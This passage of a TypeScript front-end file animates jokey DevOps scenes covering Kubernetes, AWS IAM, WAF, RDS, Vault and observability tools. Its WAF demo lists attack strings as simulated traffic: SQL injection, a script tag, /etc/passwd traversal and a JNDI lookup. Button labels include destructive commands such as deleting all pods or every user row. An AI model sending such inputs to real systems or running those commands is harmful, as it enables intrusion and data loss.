      const pod = document.createElement("span");
      pod.className = "flying-pod";
      pod.innerHTML = POD;
      pod.style.left = `${from.left - s.left + from.width / 2 - 11}px`;
      pod.style.top = `${from.top - s.top + 4}px`;
      stage.append(pod);
      const dx = to.left - from.left - from.width / 2 + 11;
      const dy = to.top - from.top - 4;
      const anim = pod.animate(
        [
          { transform: "translate(0, 0)" },
          { transform: `translate(${dx / 2}px, ${dy - 36}px)`, offset: 0.5 },
          { transform: `translate(${dx}px, ${dy}px)` },
        ],
        { duration: reduceMotion ? 1 : 650, easing: "ease-in-out", fill: "forwards" },
      );
      anim.onfinish = () => {
        pod.remove();
        slot.classList.add("is-full");
        slot.innerHTML = POD;
        count.textContent = String(++placed);
        done();
      };
    };

    btn.addEventListener("click", () => {
      btn.disabled = true;
      const free = okSlots.find((x) => !x.classList.contains("is-full"));
      if (free) {
        status.textContent = "kube-scheduler: binding pod";
        place(free, () => {
          status.textContent = "kube-scheduler: idle";
          hint.textContent = "node-3 has a taint. nobody goes there.";
          btn.disabled = false;
        });
        return;
      }
      const spareFree = spareSlots.find((x) => !x.classList.contains("is-full"));
      if (!spare.classList.contains("is-added")) {
        status.textContent = "0/3 nodes available: insufficient cpu";
        hint.textContent = "1 node had untolerated taint {NoSchedule}";
        pending.classList.add("is-waiting");
        later("sched", 1600, () => {
          pending.classList.remove("is-waiting");
          spare.classList.add("is-added");
          status.textContent = "cluster-autoscaler: added node-4";
          later("sched", 500, () =>
            place(spareSlots[0], () => {
              hint.textContent = "scaled out. somebody check the bill.";
              btn.disabled = false;
            }),
          );
        });
        return;
      }
      if (spareFree) {
        place(spareFree, () => {
          status.textContent = "cluster full again";
          hint.textContent = "next click: kubectl delete pods --all";
          btn.disabled = false;
        });
        return;
      }
      [...okSlots, ...spareSlots].forEach((x) => {
        x.classList.remove("is-full");
        x.innerHTML = "";
      });
      spare.classList.remove("is-added");
      placed = 0;
      count.textContent = "0";
      status.textContent = "kubectl delete pods --all";
      hint.textContent = "find it a home";
      btn.disabled = false;
    });
  }

  /* 26. Liveness probe: three failures and the kubelet restarts the pod. */
  const probe = scenesRoot.querySelector<HTMLElement>('[data-scene="probe"]');
  if (probe) {
    const btn = probe.querySelector<HTMLButtonElement>("[data-probe-btn]")!;
    const status = probe.querySelector<HTMLElement>("[data-probe-status]")!;
    const reply = probe.querySelector<HTMLElement>("[data-probe-reply]")!;
    const hint = probe.querySelector<HTMLElement>("[data-probe-hint]")!;
    let restarts = 0;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      probe.dataset.phase = "sick";
      [1, 2, 3].forEach((n) =>
        later("probe", n * 800, () => {
          reply.textContent = `500 (${n}/3)`;
        }),
      );
      later("probe", 3000, () => {
        probe.dataset.phase = "restarting";
        restarts++;
        reply.textContent = "killing container";
        status.textContent = `web-7f9c4: restarting, restarts ${restarts}`;
      });
      later("probe", 3800, () => {
        probe.dataset.phase = "ok";
        reply.textContent = "200 OK";
        status.textContent = `web-7f9c4: Running, restarts ${restarts}`;
        hint.textContent = restarts >= 3 ? "CrashLoopBackOff is coming" : "fixed by turning it off and on";
        btn.disabled = false;
      });
    });
  }

  /* 27. Namespace stuck Terminating, until the finalizer goes. */
  const ns = scenesRoot.querySelector<HTMLElement>('[data-scene="ns"]');
  if (ns) {
    const btn = ns.querySelector<HTMLButtonElement>("[data-ns-btn]")!;
    const status = ns.querySelector<HTMLElement>("[data-ns-status]")!;
    const hint = ns.querySelector<HTMLElement>("[data-ns-hint]")!;
    const days = ns.querySelector<HTMLElement>("[data-ns-days]")!;
    days.textContent = String(Math.floor((Date.now() - Date.UTC(2023, 3, 11)) / 86_400_000));
    btn.addEventListener("click", () => {
      btn.disabled = true;
      ns.dataset.phase = "gone";
      status.textContent = "namespace/old-project deleted. finally.";
      hint.textContent = "do not tell anyone how";
      later("ns", 3600, () => {
        ns.dataset.phase = "stuck";
        status.textContent = "namespace/old-project: Terminating";
        hint.textContent = "you are not supposed to do this";
        btn.disabled = false;
      });
    });
  }

  /* 28. Helm: wrap a 50-line manifest in templates until it is 450 lines. */
  const helm = scenesRoot.querySelector<HTMLElement>('[data-scene="helm"]');
  if (helm) {
    const btn = helm.querySelector<HTMLButtonElement>("[data-helm-btn]")!;
    const status = helm.querySelector<HTMLElement>("[data-helm-status]")!;
    const hint = helm.querySelector<HTMLElement>("[data-helm-hint]")!;
    btn.addEventListener("click", () => {
      const n = (Number(helm.dataset.layers) + 1) % 5;
      helm.dataset.layers = String(n);
      status.textContent = n === 0 ? "deployment.yaml: 50 lines" : `chart: ${50 + n * 100} lines`;
      hint.textContent =
        n === 4
          ? "400 lines of Go templates to change one image tag"
          : n === 0
            ? "all we want is a new image tag"
            : "simplicity, wrapped";
      btn.textContent = n === 4 ? "Just use kubectl" : "Template it";
    });
  }

  /* 29. Ingress and Service break up over a path rewrite. */
  const ingress = scenesRoot.querySelector<HTMLElement>('[data-scene="ingress"]');
  if (ingress) {
    const btn = ingress.querySelector<HTMLButtonElement>("[data-ingress-btn]")!;
    const status = ingress.querySelector<HTMLElement>("[data-ingress-status]")!;
    const hint = ingress.querySelector<HTMLElement>("[data-ingress-hint]")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      ingress.dataset.phase = "broken";
      status.textContent = "ingress → service: 502 Bad Gateway";
      hint.textContent = "it's complicated";
      later("ingress", 3400, () => {
        ingress.dataset.phase = "love";
        status.textContent = "ingress → service: 200 OK";
        hint.textContent = "back together. it was a missing slash.";
        btn.disabled = false;
      });
    });
  }

  /* 30. CKA exam: the clock runs, the docs tabs multiply. */
  const cka = scenesRoot.querySelector<HTMLElement>('[data-scene="cka"]');
  if (cka) {
    const btn = cka.querySelector<HTMLButtonElement>("[data-cka-btn]")!;
    const timer = cka.querySelector<HTMLElement>("[data-cka-timer]")!;
    const tabsEl = cka.querySelector<HTMLElement>("[data-cka-tabs]")!;
    const row = cka.querySelector<HTMLElement>("[data-cka-tabrow]")!;
    const hint = cka.querySelector<HTMLElement>("[data-cka-hint]")!;
    const pages = ["kubectl cheat sheet", "pod.spec", "network policies", "etcd backup", "rbac"];
    const START = 2 * 3600 - 2;
    let left = START;
    const show = () => {
      const h = Math.floor(left / 3600);
      const m = Math.floor((left % 3600) / 60);
      const s = left % 60;
      timer.textContent = `${h}:${String(m).padStart(2, "0")}:${String(s).padStart(2, "0")}`;
    };
    window.setInterval(() => {
      if (!cka.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      left = Math.max(0, left - 1);
      show();
    }, 1000);
    btn.addEventListener("click", () => {
      const open = row.children.length;
      if (open > pages.length) {
        row.replaceChildren(row.firstElementChild!);
        left = START;
        show();
        tabsEl.textContent = "1";
        hint.textContent = "passed with 67%. typed alias k=kubectl into google.";
        return;
      }
      const tab = document.createElement("span");
      tab.className = "tab";
      tab.textContent = pages[open - 1];
      row.append(tab);
      tabsEl.textContent = String(open + 1);
      left = Math.max(0, left - 7 * 60);
      show();
      hint.textContent = open + 1 > pages.length ? "vim: how do I quit" : "copy-paste speed is the real exam";
    });
  }

  /* 31. CrashLoopBackOff: read the logs, set the env var. */
  const crash = scenesRoot.querySelector<HTMLElement>('[data-scene="crash"]');
  if (crash) {
    const btn = crash.querySelector<HTMLButtonElement>("[data-crash-btn]")!;
    const status = crash.querySelector<HTMLElement>("[data-crash-status]")!;
    const nEl = crash.querySelector<HTMLElement>("[data-crash-n]")!;
    const hint = crash.querySelector<HTMLElement>("[data-crash-hint]")!;
    const bubble = crash.querySelector<HTMLElement>(".crash-bubble")!;
    let n = 14;
    window.setInterval(() => {
      if (crash.dataset.phase === "running") return;
      if (!crash.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      nEl.textContent = String(++n);
      bubble.textContent = `I restarted it ${n} times. It's still your fault.`;
    }, 2400);
    btn.addEventListener("click", () => {
      if (crash.dataset.phase === "loop") {
        crash.dataset.phase = "logs";
        hint.textContent = "there it is";
        btn.textContent = "Set DATABASE_URL";
      } else if (crash.dataset.phase === "logs") {
        crash.dataset.phase = "running";
        status.textContent = "api-5d8f: Running";
        hint.textContent = "it was your fault. it's fixed.";
        btn.disabled = true;
        later("crash", 4000, () => {
          n = 14;
          nEl.textContent = "14";
          bubble.textContent = "I restarted it 14 times. It's still your fault.";
          crash.dataset.phase = "loop";
          status.textContent = "api-5d8f: CrashLoopBackOff";
          hint.textContent = "someone deleted the secret";
          btn.textContent = "kubectl logs --previous";
          btn.disabled = false;
        });
      }
    });
  }

  /* 32. Lambda cold start: slow first, fast warm, frozen again when idle. */
  const lambda = scenesRoot.querySelector<HTMLElement>('[data-scene="lambda"]');
  if (lambda) {
    const btn = lambda.querySelector<HTMLButtonElement>("[data-lambda-btn]")!;
    const status = lambda.querySelector<HTMLElement>("[data-lambda-status]")!;
    const time = lambda.querySelector<HTMLElement>("[data-lambda-time]")!;
    const hint = lambda.querySelector<HTMLElement>("[data-lambda-hint]")!;
    let idle = 0;
    const freezeLater = () => {
      clearTimeout(idle);
      idle = window.setTimeout(() => {
        lambda.dataset.phase = "cold";
        status.textContent = "λ web-fn: cold";
        hint.textContent = "idle for 8 seconds. frozen again.";
      }, 8000);
    };
    btn.addEventListener("click", () => {
      if (lambda.dataset.phase === "starting") return;
      if (lambda.dataset.phase === "cold") {
        lambda.dataset.phase = "starting";
        btn.disabled = true;
        status.textContent = "λ web-fn: cold start…";
        time.textContent = "…";
        later("lambda", 2300, () => {
          lambda.dataset.phase = "warm";
          status.textContent = "λ web-fn: warm";
          time.textContent = "2,300 ms";
          hint.textContent = "invoke again while it's warm";
          btn.disabled = false;
          freezeLater();
        });
        return;
      }
      time.textContent = `${30 + Math.floor(Math.random() * 20)} ms`;
      hint.textContent = "warm and fast. don't leave it alone.";
      freezeLater();
    });
  }

  /* 33. IAM: AccessDenied, louder, then the policy nobody should write. */
  const iam = scenesRoot.querySelector<HTMLElement>('[data-scene="iam"]');
  if (iam) {
    const btn = iam.querySelector<HTMLButtonElement>("[data-iam-btn]")!;
    const status = iam.querySelector<HTMLElement>("[data-iam-status]")!;
    const hint = iam.querySelector<HTMLElement>("[data-iam-hint]")!;
    const steps = [
      { status: "s3:GetObject on reports/2026.csv", hint: "you definitely have permission", next: "Try again" },
      { status: "AccessDenied", hint: "maybe it's eventual consistency", next: "Try again, but louder" },
      { status: "AccessDenied. still.", hint: "you have one idea left", next: 'Action: *, Resource: *' },
      { status: "it works. security has left the chat.", hint: "least privilege, most regret", next: "Revert to least privilege" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(iam.dataset.step) + 1) % steps.length;
      iam.dataset.step = String(step);
      status.textContent = steps[step].status;
      hint.textContent = steps[step].hint;
      btn.textContent = steps[step].next;
    });
  }

  /* 34. us-east-1: deploy there and take half the internet with you. */
  const useast = scenesRoot.querySelector<HTMLElement>('[data-scene="useast"]');
  if (useast) {
    const btn = useast.querySelector<HTMLButtonElement>("[data-useast-btn]")!;
    const status = useast.querySelector<HTMLElement>("[data-useast-status]")!;
    const hint = useast.querySelector<HTMLElement>("[data-useast-hint]")!;
    btn.addEventListener("click", () => {
      btn.disabled = true;
      useast.dataset.phase = "down";
      status.textContent = "us-east-1 is having a moment. so is half the internet.";
      hint.textContent = "multi-region was on the roadmap";
      later("useast", 4500, () => {
        useast.dataset.phase = "ok";
        status.textContent = "all regions: operational";
        hint.textContent = "the post-mortem will say 'a small configuration change'";
        btn.disabled = false;
      });
    });
  }

  /* 35. GitHub Actions: queue, build, test matrix, deploy. */
  const actions = scenesRoot.querySelector<HTMLElement>('[data-scene="actions"]');
  if (actions) {
    const btn = actions.querySelector<HTMLButtonElement>("[data-actions-btn]")!;
    const status = actions.querySelector<HTMLElement>("[data-actions-status]")!;
    const hint = actions.querySelector<HTMLElement>("[data-actions-hint]")!;
    const job = (name: string) => actions.querySelector<HTMLElement>(`[data-job="${name}"]`)!;
    const set = (name: string, state: string) => (job(name).dataset.state = state);
    const all = ["build", "ubuntu", "windows", "macos", "deploy"];
    btn.addEventListener("click", () => {
      btn.disabled = true;
      all.forEach((n) => set(n, "idle"));
      set("build", "queued");
      status.textContent = "Waiting for a runner to pick up this job…";
      hint.textContent = "minutes billed: 0";
      const steps: [number, () => void][] = [
        [1300, () => { set("build", "running"); status.textContent = "ci.yml: build running"; }],
        [2300, () => { set("build", "ok"); ["ubuntu", "windows", "macos"].forEach((n) => set(n, "running")); status.textContent = "ci.yml: test matrix running"; }],
        [3000, () => set("ubuntu", "ok")],
        [3900, () => set("windows", "ok")],
        [5000, () => { set("macos", "ok"); set("deploy", "running"); status.textContent = "ci.yml: deploying"; }],
        [6000, () => {
          set("deploy", "ok");
          status.textContent = "ci.yml: succeeded in 4m 12s";
          hint.textContent = "minutes billed: 47 (macOS counts 10×)";
          btn.textContent = "git push again";
          btn.disabled = false;
        }],
      ];
      steps.forEach(([ms, fn]) => later("actions", ms, fn));
    });
  }

  /* 36. Docker image scan: fat image, distroless, then curl "for debugging". */
  const trivy = scenesRoot.querySelector<HTMLElement>('[data-scene="trivy"]');
  if (trivy) {
    const btn = trivy.querySelector<HTMLButtonElement>("[data-trivy-btn]")!;
    const status = trivy.querySelector<HTMLElement>("[data-trivy-status]")!;
    const size = trivy.querySelector<HTMLElement>("[data-trivy-size]")!;
    const hint = trivy.querySelector<HTMLElement>("[data-trivy-hint]")!;
    const bars = [...trivy.querySelectorAll<HTMLElement>("[data-sev-bar]")];
    const nums = [...trivy.querySelectorAll<HTMLElement>("[data-sev-n]")];
    const states = [
      { image: "fat", size: "1.2 GB", counts: [3, 12, 48, 90], status: "trivy image web:latest", hint: "shift left, they said", next: "Switch to distroless" },
      { image: "slim", size: "38 MB", counts: [0, 0, 2, 5], status: "trivy: clean-ish. ship it.", hint: "no shell, no curl, no problems", next: "Add curl for debugging" },
      { image: "debug", size: "410 MB", counts: [1, 6, 21, 44], status: "trivy: curl brought friends", hint: "it was just for debugging", next: "Back to the fat image" },
    ];
    let i = 0;
    btn.addEventListener("click", () => {
      i = (i + 1) % states.length;
      const st = states[i];
      trivy.dataset.image = st.image;
      size.textContent = st.size;
      status.textContent = st.status;
      hint.textContent = st.hint;
      btn.textContent = st.next;
      st.counts.forEach((c, k) => {
        bars[k].style.setProperty("--v", String(c));
        nums[k].textContent = String(c);
      });
    });
  }

  /* 37. Secrets: pre-commit blocks, push protection blocks, then rotate. */
  const secrets = scenesRoot.querySelector<HTMLElement>('[data-scene="secrets"]');
  if (secrets) {
    const btn = secrets.querySelector<HTMLButtonElement>("[data-secrets-btn]")!;
    const status = secrets.querySelector<HTMLElement>("[data-secrets-status]")!;
    const stamp = secrets.querySelector<HTMLElement>("[data-secrets-stamp]")!;
    const hint = secrets.querySelector<HTMLElement>("[data-secrets-hint]")!;
    const steps = [
      { status: 'git commit -m "quick fix"', stamp: "", hint: "it's only for a minute", next: "Commit" },
      { status: "pre-commit: 2 secrets found", stamp: "BLOCKED by gitleaks", hint: "nice try", next: "git commit --no-verify" },
      { status: "push rejected: secret scanning", stamp: "push protection", hint: "GitHub saw it too", next: "Rotate the keys" },
      { status: "keys rotated. moved to Secrets Manager.", stamp: "", hint: "the old key now leads nowhere", next: "Start over" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(secrets.dataset.step) + 1) % steps.length;
      secrets.dataset.step = String(step);
      status.textContent = steps[step].status;
      if (steps[step].stamp) stamp.textContent = steps[step].stamp;
      hint.textContent = steps[step].hint;
      btn.textContent = steps[step].next;
    });
  }

  /* 38. Security group: port 22 open to the world, then restricted. */
  const sg = scenesRoot.querySelector<HTMLElement>('[data-scene="sg"]');
  if (sg) {
    const btn = sg.querySelector<HTMLButtonElement>("[data-sg-btn]")!;
    const status = sg.querySelector<HTMLElement>("[data-sg-status]")!;
    const count = sg.querySelector<HTMLElement>("[data-sg-count]")!;
    const hint = sg.querySelector<HTMLElement>("[data-sg-hint]")!;
    let fails = 1204;
    window.setInterval(() => {
      if (sg.dataset.phase !== "open") return;
      if (!sg.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      fails += 1 + Math.floor(Math.random() * 4);
      count.textContent = String(fails);
    }, 500);
    btn.addEventListener("click", () => {
      const open = sg.dataset.phase === "open";
      sg.dataset.phase = open ? "closed" : "open";
      status.textContent = open ? "sg-web: 22/tcp from 10.0.0.0/8" : "sg-web: 22/tcp from 0.0.0.0/0";
      hint.textContent = open ? "the bots moved on to someone else" : "it was for a quick test";
      btn.textContent = open ? "Open it for a quick test" : "Restrict to the VPN";
    });
  }

  /* 39. VPC: delete the NAT gateway, strand the private subnet. */
  const vpc = scenesRoot.querySelector<HTMLElement>('[data-scene="vpc"]');
  if (vpc) {
    const btn = vpc.querySelector<HTMLButtonElement>("[data-vpc-btn]")!;
    const status = vpc.querySelector<HTMLElement>("[data-vpc-status]")!;
    const hint = vpc.querySelector<HTMLElement>("[data-vpc-hint]")!;
    btn.addEventListener("click", () => {
      const ok = vpc.dataset.phase === "ok";
      vpc.dataset.phase = ok ? "nonat" : "ok";
      status.textContent = ok ? "apt-get update: timed out" : "private app → internet via NAT: ok";
      hint.textContent = ok ? "saved $32. lost a day." : "finops says it's expensive";
      btn.textContent = ok ? "Put the NAT gateway back" : "Delete NAT gateway (save $32/mo)";
    });
  }

  /* 40. WAF: block mode bounces attacks; count mode only writes them down. */
  const waf = scenesRoot.querySelector<HTMLElement>('[data-scene="waf"]');
  if (waf) {
    const stage = waf.querySelector<HTMLElement>("[data-waf-stage]")!;
    const btn = waf.querySelector<HTMLButtonElement>("[data-waf-btn]")!;
    const status = waf.querySelector<HTMLElement>("[data-waf-status]")!;
    const blockedEl = waf.querySelector<HTMLElement>("[data-waf-blocked]")!;
    const allowedEl = waf.querySelector<HTMLElement>("[data-waf-allowed]")!;
    const hint = waf.querySelector<HTMLElement>("[data-waf-hint]")!;
    const good = ["GET /", "GET /pricing", "POST /login", "GET /docs"];
    const bad = ["' OR 1=1 --", "<script>", "../../etc/passwd", "${jndi:ldap}"];
    let blocked = 0;
    let allowed = 0;
    let lane = 0;
    window.setInterval(() => {
      if (reduceMotion || !waf.hasAttribute("data-active") || !scenesRoot.classList.contains("is-visible")) return;
      const isBad = Math.random() < 0.45;
      const req = document.createElement("span");
      const list = isBad ? bad : good;
      req.textContent = list[Math.floor(Math.random() * list.length)];
      const block = isBad && waf.dataset.mode === "block";
      req.className = `req${isBad ? " req-bad" : ""}${block ? " req-blocked" : ""}`;
      req.style.top = `${[10, 34, 58, 82][lane++ % 4]}px`;
      stage.append(req);
      req.addEventListener("animationend", () => {
        req.remove();
        if (block) blockedEl.textContent = String(++blocked);
        else allowedEl.textContent = String(++allowed);
        if (isBad && !block) hint.textContent = `logged ${allowed} requests, blocked 0. it's fine.`;
      });
    }, 650);
    btn.addEventListener("click", () => {
      const toCount = waf.dataset.mode === "block";
      waf.dataset.mode = toCount ? "count" : "block";
      status.textContent = toCount ? "AWS WAF: count mode" : "AWS WAF: block mode";
      hint.textContent = toCount ? "we're just monitoring for now" : "bad requests bounce off";
      btn.textContent = toCount ? "Switch to block mode" : "Switch to count mode";
    });
  }

  /* 41. RDS: failover, DELETE without WHERE, point-in-time restore. */
  const rds = scenesRoot.querySelector<HTMLElement>('[data-scene="rds"]');
  if (rds) {
    const btn = rds.querySelector<HTMLButtonElement>("[data-rds-btn]")!;
    const status = rds.querySelector<HTMLElement>("[data-rds-status]")!;
    const rows = rds.querySelector<HTMLElement>("[data-rds-rows]")!;
    const hint = rds.querySelector<HTMLElement>("[data-rds-hint]")!;
    const roleA = rds.querySelector<HTMLElement>("[data-rds-role-a]")!;
    const roleB = rds.querySelector<HTMLElement>("[data-rds-role-b]")!;
    const steps = [
      { status: "rds/prod: available, Multi-AZ", rows: "4,812", a: "primary", b: "standby", hint: "Multi-AZ, for a reason", next: "Simulate AZ outage" },
      { status: "failover complete in 62 s", rows: "4,812", a: "down", b: "primary", hint: "the endpoint moved. the app barely noticed.", next: "DELETE FROM users;" },
      { status: "4,812 rows deleted. no WHERE clause.", rows: "0", a: "down", b: "primary", hint: "someone tested in prod", next: "Point-in-time restore to 14:02" },
      { status: "restored to 14:02. the intern is forgiven.", rows: "4,812", a: "down", b: "primary", hint: "backups: tested the hard way", next: "Reset" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(rds.dataset.step) + 1) % steps.length;
      const st = steps[step];
      rds.dataset.step = String(step);
      status.textContent = st.status;
      rows.textContent = st.rows;
      roleA.textContent = st.a;
      roleB.textContent = st.b;
      hint.textContent = st.hint;
      btn.textContent = st.next;
    });
  }

  const live = (el: HTMLElement) => el.hasAttribute("data-active") && scenesRoot.classList.contains("is-visible");

  /* 42. Grafana + Prometheus: live panels, a bad deploy fires an alert. */
  const grafana = scenesRoot.querySelector<HTMLElement>('[data-scene="grafana"]');
  if (grafana) {
    const btn = grafana.querySelector<HTMLButtonElement>("[data-grafana-btn]")!;
    const status = grafana.querySelector<HTMLElement>("[data-grafana-status]")!;
    const hint = grafana.querySelector<HTMLElement>("[data-grafana-hint]")!;
    const panels = ["rps", "lat", "err"].map((key) => {
      const el = grafana.querySelector<HTMLElement>(`[data-panel="${key}"]`)!;
      return { key, line: el.querySelector("[data-panel-line]")!, val: el.querySelector<HTMLElement>("[data-panel-val]")! };
    });
    const series: Record<string, number[]> = { rps: [], lat: [], err: [] };
    const sample = (key: string) => {
      const bad = grafana.dataset.phase === "bad";
      const j = Math.random();
      if (key === "rps") return bad ? 260 + j * 40 : 300 + j * 60;
      if (key === "lat") return bad ? 820 + j * 260 : 120 + j * 60;
      return bad ? 4 + j * 3 : 0.2 + j * 0.3;
    };
    const max: Record<string, number> = { rps: 400, lat: 1200, err: 8 };
    const unit: Record<string, (v: number) => string> = {
      rps: (v) => `${Math.round(v)}`,
      lat: (v) => `${Math.round(v)} ms`,
      err: (v) => `${v.toFixed(1)}%`,
    };
    const draw = () => {
      for (const p of panels) {
        const data = series[p.key];
        p.line.setAttribute(
          "points",
          data.map((v, i) => `${(i / 23) * 100},${40 - (v / max[p.key]) * 36}`).join(" "),
        );
        p.val.textContent = unit[p.key](data[data.length - 1]);
      }
    };
    for (const k of Object.keys(series)) for (let i = 0; i < 24; i++) series[k].push(sample(k));
    draw();
    window.setInterval(() => {
      if (!live(grafana)) return;
      for (const k of Object.keys(series)) {
        series[k].shift();
        series[k].push(sample(k));
      }
      draw();
    }, 600);
    btn.addEventListener("click", () => {
      const bad = grafana.dataset.phase !== "bad";
      grafana.dataset.phase = bad ? "bad" : "good";
      status.textContent = bad ? "alerts: HighLatency firing" : "alerts: 0 firing";
      hint.textContent = bad ? "p99 over 800 ms for 5 minutes" : "rolled back. the graphs calm down.";
      btn.textContent = bad ? "Roll back" : "Deploy v2.5";
    });
  }

  /* 43. Loki: a live log stream; filter for errors. */
  const loki = scenesRoot.querySelector<HTMLElement>('[data-scene="loki"]');
  if (loki) {
    const btn = loki.querySelector<HTMLButtonElement>("[data-loki-btn]")!;
    const status = loki.querySelector<HTMLElement>("[data-loki-status]")!;
    const hint = loki.querySelector<HTMLElement>("[data-loki-hint]")!;
    const box = loki.querySelector<HTMLElement>("[data-loki-logs]")!;
    const info = [
      'level=info msg="GET /health 200" dur=2ms',
      'level=info msg="cache hit" key=user:42',
      'level=info msg="GET /pricing 200" dur=38ms',
      'level=debug msg="pool size" n=12',
      'level=info msg="job done" id=7f3a',
    ];
    const errors = [
      'level=error msg="TODO: handle this"',
      'level=error msg="connection reset by peer"',
      'level=error msg="TODO: handle this"',
    ];
    let errCount = 48_212;
    const add = () => {
      const isErr = Math.random() < 0.3;
      const line = document.createElement("span");
      line.className = `log-line${isErr ? " log-err" : ""}`;
      line.textContent = isErr ? errors[Math.floor(Math.random() * errors.length)] : info[Math.floor(Math.random() * info.length)];
      if (isErr) errCount++;
      box.append(line);
      while (box.children.length > 30) box.firstElementChild?.remove();
      const visible = [...box.children].filter((c) => getComputedStyle(c).display !== "none");
      visible.slice(0, Math.max(0, visible.length - 6)).forEach((c) => c.remove());
    };
    for (let i = 0; i < 6; i++) add();
    window.setInterval(() => {
      if (live(loki)) add();
    }, 700);
    btn.addEventListener("click", () => {
      const on = loki.dataset.filter !== "on";
      loki.dataset.filter = on ? "on" : "off";
      status.textContent = on ? '{app="web"} |= "error"' : '{app="web"}';
      hint.textContent = on ? `${errCount.toLocaleString("en-US")} errors. most say "TODO: handle this".` : "somewhere in here is the answer";
      btn.textContent = on ? "Clear filter" : '|= "error"';
      while (box.children.length < 6) add();
    });
  }

  /* 44. OpenTelemetry: find the slow span, add the index. */
  const otel = scenesRoot.querySelector<HTMLElement>('[data-scene="otel"]');
  if (otel) {
    const btn = otel.querySelector<HTMLButtonElement>("[data-otel-btn]")!;
    const status = otel.querySelector<HTMLElement>("[data-otel-status]")!;
    const hint = otel.querySelector<HTMLElement>("[data-otel-hint]")!;
    const steps = [
      { status: "trace 7f3a91: 2.4 s", hint: "2.4 seconds to check out", next: "Find the slow span" },
      { status: "db.query orders: 1.8 s of 2.4 s", hint: "the database did it", next: "CREATE INDEX on orders" },
      { status: "trace 9b21c4: 0.4 s", hint: "one index. six times faster.", next: "Reset" },
    ];
    btn.addEventListener("click", () => {
      const step = (Number(otel.dataset.step) + 1) % steps.length;
      otel.dataset.step = String(step);
      status.textContent = steps[step].status;
      hint.textContent = steps[step].hint;
      btn.textContent = steps[step].next;
    });
  }

  /* 45. eBPF: attach a probe, count syscalls, spot the shell. */
  const ebpf = scenesRoot.querySelector<HTMLElement>('[data-scene="ebpf"]');
  if (ebpf) {
    const btn = ebpf.querySelector<HTMLButtonElement>("[data-ebpf-btn]")!;
    const status = ebpf.querySelector<HTMLElement>("[data-ebpf-status]")!;
    const count = ebpf.querySelector<HTMLElement>("[data-ebpf-count]")!;
    const hint = ebpf.querySelector<HTMLElement>("[data-ebpf-hint]")!;
    let seen = 0;
    window.setInterval(() => {
      if (ebpf.dataset.phase !== "on" || !live(ebpf)) return;
      seen += 800 + Math.floor(Math.random() * 600);
      count.textContent = seen.toLocaleString("en-US");
    }, 300);
    btn.addEventListener("click", () => {
      const on = ebpf.dataset.phase !== "on";
      ebpf.dataset.phase = on ? "on" : "off";
      status.textContent = on ? "eBPF probe: attached to sys_enter" : "eBPF probe: detached";
      hint.textContent = on ? "nginx just spawned a shell. that's new." : "no agents, no restarts";
      btn.textContent = on ? "Detach probe" : "Attach probe";
    });
  }

  /* 46. Vault: dynamic creds rotate; a restart seals it until 3 keys arrive. */
  const vault = scenesRoot.querySelector<HTMLElement>('[data-scene="vault"]');
  if (vault) {
    const btn = vault.querySelector<HTMLButtonElement>("[data-vault-btn]")!;
    const status = vault.querySelector<HTMLElement>("[data-vault-status]")!;
    const ttlEl = vault.querySelector<HTMLElement>("[data-vault-ttl]")!;
    const user = vault.querySelector<HTMLElement>("[data-vault-user]")!;
    const old = vault.querySelector<HTMLElement>("[data-vault-old]")!;
    const shares = vault.querySelector<HTMLElement>("[data-vault-shares]")!;
    const hint = vault.querySelector<HTMLElement>("[data-vault-hint]")!;
    let ttl = 30;
    let keys = 0;
    let name = "v-app-x8f2";
    const rotate = () => {
      old.textContent = `username: ${name} (revoked)`;
      name = `v-app-${Math.random().toString(36).slice(2, 6)}`;
      user.textContent = `username: ${name}`;
      ttl = 30;
    };
    window.setInterval(() => {
      if (vault.dataset.phase !== "unsealed" || !live(vault)) return;
      ttl = Math.max(0, ttl - 1);
      ttlEl.textContent = String(ttl);
      if (ttl === 0) rotate();
    }, 1000);
    btn.addEventListener("click", () => {
      if (vault.dataset.phase === "unsealed") {
        vault.dataset.phase = "sealed";
        keys = 0;
        status.textContent = "vault: sealed";
        shares.textContent = "unseal keys: 0 of 3";
        hint.textContent = "who has the unseal keys?";
        btn.textContent = "Enter unseal key 1";
        return;
      }
      keys++;
      shares.textContent = `unseal keys: ${keys} of 3`;
      if (keys < 3) {
        btn.textContent = `Enter unseal key ${keys + 1}`;
        hint.textContent = keys === 1 ? "the second one is on Dave's laptop" : "the third one is in a safe. somewhere.";
        return;
      }
      vault.dataset.phase = "unsealed";
      status.textContent = "vault: unsealed";
      hint.textContent = "dynamic secrets rotate themselves";
      btn.textContent = "Restart Vault";
      rotate();
    });
  }

  /* 47. External Secrets Operator: rotate upstream, wait, or force a sync. */
  const eso = scenesRoot.querySelector<HTMLElement>('[data-scene="eso"]');
  if (eso) {
    const btn = eso.querySelector<HTMLButtonElement>("[data-eso-btn]")!;
    const status = eso.querySelector<HTMLElement>("[data-eso-status]")!;
    const src = eso.querySelector<HTMLElement>("[data-eso-src]")!;
    const dst = eso.querySelector<HTMLElement>("[data-eso-dst]")!;
    const hint = eso.querySelector<HTMLElement>("[data-eso-hint]")!;
    let version = 3;
    btn.addEventListener("click", () => {
      if (eso.dataset.phase === "synced") {
        version++;
        src.textContent = `v${version}`;
        eso.dataset.phase = "stale";
        status.textContent = `secret rotated to v${version}. pods still on v${version - 1}.`;
        hint.textContent = "refreshInterval: 1h. see you in an hour.";
        btn.textContent = "kubectl annotate force-sync";
        return;
      }
      btn.disabled = true;
      eso.dataset.phase = "syncing";
      status.textContent = "ESO: syncing…";
      later("eso", 1400, () => {
        dst.textContent = `v${version}`;
        eso.dataset.phase = "synced";
        status.textContent = "ExternalSecret db-creds: SecretSynced";
        hint.textContent = "now restart the pods. yes, really.";
        btn.textContent = "Rotate in Secrets Manager";
        btn.disabled = false;
      });
    });
  }

  /* 48. SonarQube: one test away from the gate. */
  const sonar = scenesRoot.querySelector<HTMLElement>('[data-scene="sonar"]');
  if (sonar) {
    const btn = sonar.querySelector<HTMLButtonElement>("[data-sonar-btn]")!;
    const status = sonar.querySelector<HTMLElement>("[data-sonar-status]")!;
